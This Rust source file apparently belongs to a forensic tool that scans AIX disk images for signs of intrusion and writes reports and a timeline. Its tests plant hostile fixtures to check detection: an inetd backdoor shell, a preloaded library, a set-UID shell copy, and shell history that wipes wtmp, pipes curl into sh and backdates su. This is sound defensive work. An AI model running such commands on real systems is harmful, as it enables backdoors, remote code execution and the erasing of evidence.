        let mut dirs = vec![(ROOT_INO, base.clone(), false)];
        while let Some((d, dir, hidden)) = dirs.pop() {
            let Ok(list) = fs.readdir(d) else {
                unreadable += 1;
                continue;
            };
            for e in list {
                let path = format!("{dir}/{}", lossy(&e.name));
                let Ok(attr) = fs.stat(e.ino) else {
                    unreadable += 1;
                    continue;
                };
                if attr.is_dir() {
                    if !seen.insert(e.ino) {
                        continue;
                    }
                    let covered = hidden || points.contains(path.as_str());
                    dirs.push((e.ino, path.clone(), covered));
                }
                if !hidden {
                    s.by_path.insert(path.clone(), s.entries.len());
                }
                s.entries.push(Entry { group: &t.name, v, attr, path, hidden, dead: None });
            }
        }
        for d in v.deleted.iter().filter(|d| d.is_file()) {
            let path = format!("{base}/(deleted) {}", lossy(&d.file_name()));
            s.entries.push(Entry {
                group: &t.name,
                v,
                attr: d.attr.clone(),
                path,
                hidden: false,
                dead: Some(d),
            });
        }
    }
    if unreadable > 0 {
        s.notes.push(format!("{unreadable} files or directories could not be read"));
    }
    s
}

/// Volumes of each AIX installation with their mount points, then those left over.
fn systems<'a>(targets: &'a [Target<'a>]) -> Vec<(String, Mounts<'a>)> {
    let all: Vec<(usize, &'a Volume)> = targets
        .iter()
        .enumerate()
        .flat_map(|(t, x)| x.set.volumes.iter().map(move |v| (t, v)))
        .filter(|(_, v)| fs_of(v).is_some())
        .collect();
    let key = |v: &Volume| v as *const Volume;
    let table = |v: &Volume| -> Option<Vec<u8>> {
        let fs = fs_of(v)?;
        fs.resolve("/etc/passwd").ok()?;
        content(v, fs.resolve("/etc/filesystems").ok()?, 1 << 20)
    };
    let roots: Vec<_> = all.iter().filter_map(|&(t, v)| Some((t, v, table(v)?))).collect();
    let mut used: HashSet<*const Volume> = roots.iter().map(|r| key(r.1)).collect();
    let mut out = vec![];
    for (t, root, table) in &roots {
        let mut mounts: Mounts = vec![("/".into(), *t, root)];
        for (at, a) in stanzas(table) {
            let Some(lv) = a.get("dev").and_then(|d| d.strip_prefix("/dev/")) else { continue };
            // The same VG first; names are only unique within a system.
            let mut candidates: Vec<_> =
                all.iter().filter(|(_, v)| v.name == lv && !used.contains(&key(v))).collect();
            candidates.sort_by_key(|c| c.0 != *t);
            if let (Some((t, v)), true) = (candidates.first(), at.starts_with('/') && at != "/") {
                used.insert(key(v));
                mounts.push((at, *t, v));
            }
        }
        out.push((format!("AIX system on {}/{}", targets[*t].name, root.name), mounts));
    }
    for (t, v) in all {
        if !used.contains(&key(v)) {
            let name = format!("{}/{}", targets[t].name, v.name);
            out.push((format!("volume {name}, which belongs to no system found"), vec![("/".into(), t, v)]));
        }
    }
    out
}

pub fn hunt(targets: &[Target]) -> Outcome {
    let mut out = Outcome::default();
    for (name, mounts) in systems(targets) {
        crate::progress::say(&format!("looking for signs of tampering: {name}"));
        let mut s = load(targets, &mounts);
        if s.get("/etc/passwd").is_some() {
            s.accounts();
            s.login_records();
            s.su();
            s.logs();
            s.signatures();
            s.lone_changes();
        }
        s.command_files();
        s.run_by_root();
        s.remote_access();
        s.files();
        s.deletions();
        let mut n: HashMap<&str, usize> = HashMap::new();
        for x in s.out {
            let n = n.entry(x.kind).or_default();
            *n += 1;
            if *n <= MAX_SAME {
                out.signs.push(x);
            }
        }
        let on: Vec<String> = mounts.iter().map(|(at, _, v)| format!("{} on {at}", v.name)).collect();
        out.notes.push(format!("{name}: {}", on.join(", ")));
        out.notes.extend(s.notes.into_iter().map(|n| format!("  {n}")));
        let mut over: Vec<_> = n.into_iter().filter(|n| n.1 > MAX_SAME).collect();
        over.sort();
        out.notes.extend(over.iter().map(|(k, n)| format!("  \"{k}\": {n} in all, {MAX_SAME} listed")));
    }
    out.sort();
    out
}

// -------------------------------------------------------------------- reports

pub fn summary(o: &Outcome, out: &mut dyn Write) -> Result<()> {
    for n in &o.notes {
        writeln!(out, "- {n}")?;
    }
    for l in [Level::High, Level::Medium, Level::Info] {
        let mut kinds: BTreeMap<&str, usize> = BTreeMap::new();
        for s in o.signs.iter().filter(|s| s.level == l) {
            *kinds.entry(s.kind).or_default() += 1;
        }
        writeln!(out, "{l:?}: {}", if kinds.is_empty() { "none" } else { "" })?;
        for (k, n) in kinds {
            writeln!(out, "  {n:>4}  {k}")?;
        }
    }
    writeln!(out, "These are leads to follow up, not proof.")?;
    Ok(())
}

pub fn write(dir: &Path, o: &Outcome, targets: &[Target], ids: &Ids, time: &str) -> Result<()> {
    let create = |n: &str| -> Result<_> {
        let f = OpenOptions::new().write(true).create_new(true).mode(0o600).open(dir.join(n))?;
        Ok(std::io::BufWriter::new(f))
    };
    let mut f = create("signs.txt")?;
    writeln!(f, "SIGNS OF INTRUSION, TAMPERING OR COVER-UP, {time} UTC\n")?;
    writeln!(f, "Leads, not proof. Updates, administrators and applications cause many of these.")?;
    writeln!(f, "Passwords in command lines are masked where recognised. Times are UTC.\n")?;
    summary(o, &mut f)?;
    for same in o.signs.chunk_by(|a, b| (a.level, a.kind) == (b.level, b.kind)) {
        writeln!(f, "\n[{:?}] {}", same[0].level, same[0].kind)?;
        for s in same {
            let when = s.time.map_or(String::new(), |t| format!("{}  ", utc(t)));
            writeln!(f, "  {when}{} ({}/{}, inode {})", s.path, s.group, s.volume, s.ino)?;
            if !s.detail.is_empty() {
                writeln!(f, "      {}", s.detail)?;
            }
            for d in &s.disks {
                writeln!(f, "      on {}", disk_line(d, ids))?;
            }
        }
    }
    f.flush()?;

    let mut f = create("signs.tsv")?;
    writeln!(
        f,
        "level\tsign\ttime_utc\tdetail\tgroup\tvolume\tpath\tinode\tstate\tdisk\tblock_device\twwn\tlun"
    )?;
    for s in &o.signs {
        let ids: Vec<_> = s.disks.iter().filter_map(|d| ids.get(d)).collect();
        let join = |g: &dyn Fn(&crate::diskid::DiskId) -> String| {
            ids.iter().map(|d| g(d)).collect::<Vec<_>>().join("; ")
        };
        writeln!(
            f,
            "{:?}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}",
            s.level,
            s.kind,
            s.time.map_or(String::new(), utc),
            s.detail.replace(['\t', '\n'], " "),
            s.group,
            s.volume,
            s.path,
            s.ino,
            match s.path.as_str() {
                crate::raw::WHOLE | crate::raw::FREE => "raw",
                _ if s.deleted => "deleted",
                _ => "live",
            },
            join(&|d| d.path.display().to_string()),
            join(&|d| d.block_id()),
            join(&|d| d.wwns()),
            join(&|d| d.luns())
        )?;
    }
    f.flush()?;

    // Every file's times, in the "body" format of The Sleuth Kit's mactime.
    let mut f = create("timeline.body")?;
    for (_, mounts) in systems(targets) {
        for e in load(targets, &mounts).entries {
            let a = &e.attr;
            let kind = match a.mode & S_IFMT {
                S_IFDIR => 'd',
                S_IFLNK => 'l',
                S_IFREG => 'r',
                0o020000 => 'c',
                0o060000 => 'b',
                0o010000 => 'p',
                _ => 's',
            };
            let bits: String = "rwxrwxrwx"
                .chars()
                .enumerate()
                .map(|(i, c)| if a.mode >> (8 - i) & 1 == 1 { c } else { '-' })
                .collect();
            writeln!(
                f,
                "0|{}/{}:{}{}|{}|{kind}/{kind}{bits}|{}|{}|{}|{}|{}|{}|{}",
                e.group,
                e.v.name,
                e.path.replace('|', "\\x7c"),
                if e.hidden { " (under a mount point)" } else { "" },
                a.ino,
                a.uid,
                a.gid,
                a.size,
                a.atime.sec,
                a.mtime.sec,
                a.ctime.sec,
                a.otime.map_or(0, |t| t.sec)
            )?;
        }
    }
    f.flush()?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::deleted::Data;
    use crate::dev::ReadAt;
    use crate::volumes::Set;
    use std::sync::Arc;

    /// A filesystem in memory: (parent inode, name, attributes, data).
    struct Fake(Vec<(u64, Vec<u8>, Attr, Vec<u8>)>);
    impl ReadAt for Fake {
        fn size(&self) -> u64 {
            0
        }
        fn read_at(&self, _: u64, _: &mut [u8]) -> Result<()> {
            anyhow::bail!("none")
        }
    }
    impl Fake {
        fn new() -> Self {
            Self(vec![(2, b"".to_vec(), attr(2, 0o040755, 0, 0), vec![])])
        }
        fn add(&mut self, path: &str, mode: u32, uid: u32, time: i64, data: &[u8]) -> u64 {
            let mut at = 2;
            let parts: Vec<&str> = path[1..].split('/').collect();
            for (i, p) in parts.iter().enumerate() {
                let last = i + 1 == parts.len();
                if let Some(f) = self.0.iter().find(|f| f.0 == at && f.1 == p.as_bytes() && !last) {
                    at = f.2.ino;
                    continue;
                }
                let ino = self.0.len() as u64 + 2;
                let mut a = attr(ino, if last { mode } else { 0o040755 }, uid, time);
                let d = if last { data.to_vec() } else { vec![] };
                a.size = d.len() as u64;
                self.0.push((at, p.as_bytes().to_vec(), a, d));
                at = ino;
            }
            at
        }
        fn volume(self, name: &str) -> Volume {
            let dev = Arc::new(Fake(vec![]));
            Volume { name: name.into(), dev, fs: Some(Ok(Arc::new(self))), notes: vec![], deleted: vec![] }
        }
        fn node(&self, ino: u64) -> Result<&(u64, Vec<u8>, Attr, Vec<u8>)> {
            self.0.iter().find(|f| f.2.ino == ino).ok_or(anyhow::anyhow!("no inode"))
        }
    }
    fn attr(ino: u64, mode: u32, uid: u32, t: i64) -> Attr {
        let t = Time { sec: t, nsec: 0 };
        Attr {
            ino,
            mode,
            nlink: 1,
            uid,
            gid: 0,
            size: 0,
            blocks: 0,
            atime: t,
            mtime: t,
            ctime: t,
            otime: None,
        }
    }
    impl Fs for Fake {
        fn kind(&self) -> &'static str {
            "fake"
        }
        fn dev(&self) -> &dyn ReadAt {
            self
        }
        fn size(&self) -> u64 {
            0
        }
        fn block_size(&self) -> u32 {
            4096
        }
        fn notes(&self) -> &[String] {
            &[]
        }
        fn stat(&self, ino: u64) -> Result<Attr> {
            Ok(self.node(ino)?.2.clone())
        }
        fn readdir(&self, ino: u64) -> Result<Vec<DirEnt>> {
            let kids = self.0[1..].iter().filter(|f| f.0 == ino && !f.1.is_empty());
            Ok(kids.map(|f| DirEnt { name: f.1.clone(), ino: f.2.ino }).collect())
        }
        fn parent(&self, ino: u64) -> Result<u64> {
            Ok(self.node(ino)?.0)
        }
        fn map(&self, ino: u64) -> Result<FileMap> {
            let d = self.node(ino)?.3.clone();
            Ok(FileMap { size: d.len() as u64, inline: Some(d), extents: vec![] })
        }
        fn raw_inode(&self, _: u64) -> Result<(u64, Vec<u8>)> {
            Ok((0, vec![]))
        }
        fn scan_dir(&self, _: u64) -> Result<DirScan> {
            Ok(DirScan::default())
        }
        fn footprint(&self, _: u64) -> Result<Vec<(u64, u64)>> {
            Ok(vec![])
        }
        fn for_each_inode(&self, _: &mut dyn FnMut(u64, u32, u32)) -> Result<u64> {
            Ok(0)
        }
    }

    const T: i64 = 1_700_000_000;

    fn record(user: &str, kind: u16, time: i64, host: &str) -> Vec<u8> {
        let mut r = vec![0; LOGIN];
        r[..user.len()].copy_from_slice(user.as_bytes());
        r[340..342].copy_from_slice(&kind.to_be_bytes());
        r[344..352].copy_from_slice(&time.to_be_bytes());
        r[356..356 + host.len()].copy_from_slice(host.as_bytes());
        r
    }

    fn run(root: Fake, others: Vec<Volume>) -> Outcome {
        let mut volumes = vec![root.volume("hd4")];
        volumes.extend(others);
        let set = Set { volumes, ..Default::default() };
        hunt(&[Target { name: "aix-rootvg".into(), vgid: "x".into(), set: &set, mount: None }])
    }

    /// A system as it should be: only what the checks need to be content.
    fn clean() -> Fake {
        let mut f = Fake::new();
        const F: u32 = 0o100644;
        f.add("/etc/passwd", F, 0, T, b"root:!:0:0::/:/usr/bin/ksh\ndaemon:!:1:1::/etc:\n");
        f.add(
            "/etc/security/passwd",
            0o100600,
            0,
            T,
            b"root:\n\tpassword = xx\n\tlastupdate = 1699999999\n\ndaemon:\n\tpassword = *\n",
        );
        f.add(
            "/etc/filesystems",
            F,
            0,
            T,
            b"* comment\n/:\n\tdev = /dev/hd4\n\n/home:\n\tdev\t\t= /dev/hd1\n\tvfs = jfs2\n",
        );
        f.add("/etc/security/failedlogin", F, 0, T, &record("bob", 7, T, "10.0.0.9"));
        f.add(
            "/var/adm/wtmp",
            F,
            0,
            T,
            &[record("", 2, T, ""), record("bob", 7, T + 60, "10.0.0.9")].concat(),
        );
        f.add("/var/adm/sulog", F, 0, T, b"SU 12/23 09:54 + pts/0 bob-root\n");
        f.add("/var/adm/cron/log", F, 0, T, b"x");
        f.add("/var/adm/ras/errlog", F, 0, T, b"x");
        // These are in root's crontab on every AIX system.
        f.add("/var/spool/cron/crontabs/root", F, 0, T, b"#0 3 * * * /usr/sbin/skulker\n0 11 * * * /usr/bin/errclear -d S,O 30\n0 12 * * * /usr/bin/errclear -d H 90\n");
        for n in 0..5 {
            f.add(&format!("/usr/bin/prog{n}"), 0o100555, 0, T + n, b"\x01\xdfprogram");
        }
        f.add("/usr/bin/su", 0o104555, 0, T, b"\x01\xdfsu");
        f.add("/usr/bin/ksh", 0o100555, 0, T, b"\x01\xdfshell");
        let h = |b: &[u8]| crate::lvm::hex(&Sha256::digest(b));
        let tsd = format!(
            "/usr/bin/su:\n\towner = root\n\tsize = 4\n\thash_value = {}\n\n/usr/bin/ksh:\n\tsize = 7\n\thash_value = {}\n\n/usr/bin/prog0:\n\tsize = VOLATILE\n\thash_value = VOLATILE\n",
            h(b"\x01\xdfsu"),
            h(b"\x01\xdfshell")
        );
        f.add("/etc/security/tsd/tsd.dat", F, 0, T, tsd.as_bytes());
        f.add("/home/lost+found", 0o040755, 0, T, b"");
        f
    }

    #[test]
    fn a_clean_system_raises_no_alarm() {
        let mut home = Fake::new();
        home.add("/bob/.sh_history", 0o100600, 200, T, b"\x81\x01ls -l\0\0cd /tmp\0\0vi notes.txt\0\0");
        let o = run(clean(), vec![home.volume("hd1")]);
        let bad: Vec<_> = o.signs.iter().filter(|s| s.level != Level::Info).collect();
        assert!(bad.is_empty(), "{bad:#?}");
        assert!(o.notes.iter().any(|n| n.contains("2 files match, 0 differ")), "{:?}", o.notes);
        assert!(o.notes[0].contains("hd1 on /home"), "{:?}", o.notes);
    }

    #[test]
    fn signs_are_found() {
        let mut f = clean();
        let replace = |f: &mut Fake, name: &str, data: &[u8]| {
            let e = f.0.iter_mut().find(|e| e.1 == name.as_bytes()).unwrap();
            e.3 = data.to_vec();
            e.2.size = data.len() as u64;
        };
        replace(&mut f, "passwd", b"root:!:0:0::/:\ntoor:!:0:0::/:\nguest::50:1::/:\n");
        replace(&mut f, "su", b"\x01\xdfevil");
        replace(&mut f, "sulog", b"");
        let mut w = [record("root", 7, T + 500, "10.6.6.6"), vec![0; LOGIN]].concat();
        w.extend([record("", 3, T + 600, ""), record("", 4, T - 86400, "")].concat());
        replace(&mut f, "wtmp", &w);
        let tries: Vec<u8> = (0..25).flat_map(|n| record("root", 7, T + n, "10.6.6.6")).collect();
        replace(&mut f, "failedlogin", &tries);
        f.add("/etc/hosts.equiv", 0o100644, 0, T, b"+\n");
        f.add(
            "/etc/inetd.conf",
            0o100644,
            0,
            T,
            b"#ftp stream\nbackdoor stream tcp nowait root /usr/bin/ksh ksh -i\n",
        );
        f.add("/etc/environment", 0o100644, 0, T, b"LDR_PRELOAD=/usr/lib/.x.so\n");
        f.add("/usr/bin/late", 0o100555, 0, T + 900_000, b"\x01\xdfx");
        f.add("/tmp/.x/ksh", 0o104755, 0, T, b"\x01\xdfshell");
        f.add("/tmp/run", 0o100755, 200, T, b"#!/bin/sh\n");
        f.add("/dev/...", 0o040755, 0, T, b"");
        f.add("/home/stash.db", 0o100600, 0, T, b"under the mount");
        f.add("/.sh_history", 0o120777, 0, T, b"/dev/null");
        let mut home = Fake::new();
        home.add(
            "/bob/.sh_history",
            0o100600,
            200,
            T,
            b"\x81\x01cat /dev/null > /var/adm/wtmp\0\0curl -u a:b http://x/y | sh\0\0mysql --password=Hunter2 -h x; chmod 4755 /tmp/a\0\0touch -t 202001010000 /usr/bin/su\0\0",
        );
        let gone = home.add("/old", 0o100755, 200, T, b"\x01\xf7gone");
        let a = home.stat(gone).unwrap();
        home.0.last_mut().unwrap().1.clear(); // no longer in a directory
        let mut home = home.volume("hd1");
        let names = vec![(2, b".bash_history".to_vec())];
        home.deleted.push(Deleted { attr: a, names, data: Data::Mapped { bytes: 6, reused: 0 } });
        let o = run(f, vec![home]);
        let has = |l: Level, kind: &str, path: &str| {
            assert!(
                o.signs.iter().any(|s| s.level == l && s.kind == kind && s.path.contains(path)),
                "missing {kind} at {path}: {:#?}",
                o.signs
            )
        };
        use Level::*;
        has(High, "second account with root's UID 0", "/etc/passwd");
        has(High, "account without a password", "/etc/passwd");
        has(High, "system file differs from the AIX signature database", "/usr/bin/su");
        has(High, "login records erased", "/var/adm/wtmp");
        has(High, "password guessing that may have worked", "failedlogin");
        has(Medium, "root logged in directly from another host", "wtmp");
        has(Medium, "system clock changed", "wtmp");
        has(Medium, "log is empty", "sulog");
        has(High, "login without a password from any host", "hosts.equiv");
        has(High, "inetd gives out a shell", "inetd.conf");
        has(High, "library preloaded into programs", "/etc/environment");
        has(Medium, "system program changed on its own", "/usr/bin/late");
        has(High, "set-UID copy of a shell", "/tmp/.x/ksh");
        has(Medium, "program in a temporary directory", "/tmp/run");
        has(Medium, "name made to be overlooked", "/dev/...");
        has(Medium, "file hidden under a mount point", "/home/stash.db");
        has(High, "command history goes to /dev/null", "/.sh_history");
        has(Medium, "log, history or access file deleted", "bash_history");
        let c: Vec<&str> =
            o.signs.iter().filter(|s| s.kind == "suspicious command").map(|s| s.detail.as_str()).collect();
        for what in ["clears or removes logs", "downloads and runs", "set-UID", "sets file times"] {
            assert!(c.iter().any(|d| d.starts_with(what) || d.contains(what)), "{what}: {c:#?}");
        }
        assert!(!c.iter().any(|d| d.contains("Hunter2")), "{c:#?}");
    }

    #[test]
    fn times() {
        assert_eq!(utc(0), "1970-01-01 00:00:00");
        assert_eq!(utc(951_827_696), "2000-02-29 12:34:56");
        assert_eq!(utc(-1), "1969-12-31 23:59:59");
    }
}
